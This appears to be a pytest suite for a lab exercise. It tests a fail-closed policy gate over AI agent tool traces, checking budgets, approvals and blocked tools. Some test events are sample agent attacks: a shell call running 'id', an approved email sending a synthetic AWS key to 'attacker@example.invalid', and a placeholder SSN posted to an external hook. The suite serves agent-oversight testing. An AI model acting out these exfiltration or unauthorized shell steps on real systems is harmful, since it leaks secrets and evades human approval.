"""Room 00: fail-closed policy gate over agent traces."""

from __future__ import annotations

import json
import sys
from pathlib import Path

ROOM_ROOT = Path(__file__).resolve().parents[1]
REPO_ROOT = Path(__file__).resolve().parents[3]
for path in (str(REPO_ROOT), str(ROOM_ROOT / "src")):
    if path not in sys.path:
        sys.path.insert(0, path)

from boundary_schema import (  # noqa: E402
    EVENT_JSON_SCHEMA,
    POLICY_PATH,
    evaluate_python,
    evaluate_trace,
    evaluate_trace_event,
    load_trace,
    opa_available,
    validate_event_schema,
)

FIXTURE = ROOM_ROOT / "fixtures" / "violating_agent_trace.json"


def _benign_read(**overrides: object) -> dict:
    event = {
        "trace_id": "room00-benign",
        "step_index": 1,
        "tool": "lookup_ticket",
        "risk": "low",
        "approval": "NONE",
        "destination": "internal",
        "arguments": {"ticket_id": "T-100"},
        "tokens_used": 40,
        "cost_usd": 0.0003,
        "cumulative_tokens": 40,
        "cumulative_cost_usd": 0.0003,
    }
    event.update(overrides)
    return event


def test_schema_event_json_schema_is_strict() -> None:
    assert EVENT_JSON_SCHEMA["additionalProperties"] is False
    assert "tool" in EVENT_JSON_SCHEMA["required"]
    parsed = validate_event_schema(_benign_read())
    assert parsed.tool == "lookup_ticket"


def test_fail_closed_malformed_payloads_block() -> None:
    malformed_payloads = [
        None,
        "not-an-object",
        [],
        {},
        _benign_read(tool=""),
        {k: v for k, v in _benign_read().items() if k != "tool"},
        _benign_read(step_index=0),
        _benign_read(risk="critical"),
        _benign_read(approval="MAYBE"),
        _benign_read(destination="internet"),
        _benign_read(arguments="ticket"),
        _benign_read(tokens_used=-1),
        {**_benign_read(), "unexpected": True},
    ]
    for payload in malformed_payloads:
        outcome = evaluate_trace_event(payload)
        assert outcome["decision"] == "BLOCK", payload
        assert outcome["reason"] == "MALFORMED_EVENT"
        assert outcome["decision"] != "ALLOW"


def test_fail_closed_unauthorized_shell_tool() -> None:
    outcome = evaluate_trace_event(
        _benign_read(tool="shell", risk="high", arguments={"command": "id"})
    )
    assert outcome == {"decision": "BLOCK", "reason": "UNAUTHORIZED_TOOL"}


def test_fail_closed_unapproved_external_send() -> None:
    outcome = evaluate_trace_event(
        _benign_read(
            tool="send_email",
            risk="high",
            approval="NONE",
            destination="external",
            arguments={"to": "customer@example.invalid", "body": "hello"},
        )
    )
    assert outcome["decision"] == "BLOCK"
    assert outcome["reason"] == "APPROVAL_MISSING"


def test_fail_closed_secret_exfiltration_even_with_approval() -> None:
    outcome = evaluate_trace_event(
        _benign_read(
            tool="send_email",
            risk="high",
            approval="APPROVED",
            destination="external",
            arguments={
                "to": "attacker@example.invalid",
                "body": "dump SYNTHETIC_SECRET_AWS_KEY=lab-only-not-a-live-key",
            },
        )
    )
    assert outcome["decision"] == "BLOCK"
    assert outcome["reason"] == "SECRET_EGRESS"


def test_fail_closed_pii_egress() -> None:
    outcome = evaluate_trace_event(
        _benign_read(
            tool="http_post",
            risk="high",
            approval="APPROVED",
            destination="external",
            arguments={"url": "https://example.invalid/hook", "body": "SSN: 000-00-0000"},
        )
    )
    assert outcome["decision"] == "BLOCK"
    assert outcome["reason"] == "PII_EGRESS"


def test_fail_closed_step_limit_overrun() -> None:
    outcome = evaluate_trace_event(_benign_read(step_index=9))
    assert outcome == {"decision": "BLOCK", "reason": "STEP_LIMIT"}


def test_fail_closed_token_and_cost_budgets() -> None:
    tokens = evaluate_trace_event(_benign_read(cumulative_tokens=20_001))
    cost = evaluate_trace_event(_benign_read(cumulative_cost_usd=0.26))
    assert tokens == {"decision": "BLOCK", "reason": "TOKEN_BUDGET"}
    assert cost == {"decision": "BLOCK", "reason": "COST_BUDGET"}


def test_fail_closed_rejected_and_timeout_approval() -> None:
    rejected = evaluate_trace_event(
        _benign_read(tool="update_record", risk="high", approval="REJECTED")
    )
    timeout = evaluate_trace_event(
        _benign_read(tool="update_record", risk="high", approval="TIMEOUT")
    )
    assert rejected["reason"] == "APPROVAL_REJECTED"
    assert timeout["reason"] == "APPROVAL_REJECTED"
    assert rejected["decision"] == timeout["decision"] == "BLOCK"


def test_benign_read_events_are_allowed() -> None:
    for tool in ("lookup_ticket", "draft_reply", "read_file", "search_docs"):
        outcome = evaluate_trace_event(_benign_read(tool=tool))
        assert outcome == {"decision": "ALLOW", "reason": "CHECKS_PASSED"}, tool


def test_approved_mutating_action_without_secrets_is_allowed() -> None:
    outcome = evaluate_trace_event(
        _benign_read(
            tool="send_email",
            risk="high",
            approval="APPROVED",
            destination="external",
            arguments={"to": "customer@example.invalid", "body": "Your receipt is ready."},
        )
    )
    assert outcome == {"decision": "ALLOW", "reason": "CHECKS_PASSED"}


def test_fail_closed_violating_fixture_blocks_every_attack_step() -> None:
    trace = load_trace(FIXTURE)
    report = evaluate_trace(trace)
    assert report["decision"] == "BLOCK"
    by_step = {row["step_index"]: row for row in report["events"]}

    assert by_step[1]["decision"] == "ALLOW"
    assert by_step[2]["decision"] == "ALLOW"
    assert by_step[3] == {
        "index": 3,
        "step_index": 3,
        "tool": "shell",
        "decision": "BLOCK",
        "reason": "UNAUTHORIZED_TOOL",
    }
    assert by_step[4]["reason"] == "APPROVAL_MISSING"
    assert by_step[5]["reason"] == "SECRET_EGRESS"
    assert by_step[6]["decision"] == "ALLOW"
    assert by_step[9]["reason"] == "STEP_LIMIT"
    assert report["blocked_count"] >= 4
    assert report["allowed_count"] >= 2


def test_fail_closed_malformed_trace_document() -> None:
    assert evaluate_trace(None)["decision"] == "BLOCK"
    assert evaluate_trace({"events": []})["reason"] == "MALFORMED_TRACE"
    assert evaluate_trace({"trace_id": "x", "events": ["nope"]})["decision"] == "BLOCK"


def test_python_evaluator_matches_policy_file_presence() -> None:
    assert POLICY_PATH.is_file()
    text = POLICY_PATH.read_text(encoding="utf-8")
    assert "default allow := false" in text
    assert "UNAUTHORIZED_TOOL" in text
    assert "SECRET_EGRESS" in text
    assert "STEP_LIMIT" in text
    python_outcome = evaluate_python(_benign_read())
    wrapped = evaluate_trace_event(_benign_read())
    assert python_outcome == wrapped == {"decision": "ALLOW", "reason": "CHECKS_PASSED"}


def test_opa_eval_agrees_with_python_when_binary_present() -> None:
    """OPA is optional. Offline Python remains authoritative; engines must agree when opa exists."""
    from boundary_schema import evaluate_opa

    trace = json.loads(FIXTURE.read_text(encoding="utf-8"))
    if not opa_available():
        for event in trace["events"]:
            assert evaluate_trace_event(event) == evaluate_python(event)
        return
    for event in trace["events"]:
        python_outcome = evaluate_python(event)
        opa_outcome = evaluate_opa(event)
        assert opa_outcome["decision"] == python_outcome["decision"]
        assert evaluate_trace_event(event)["decision"] == python_outcome["decision"]
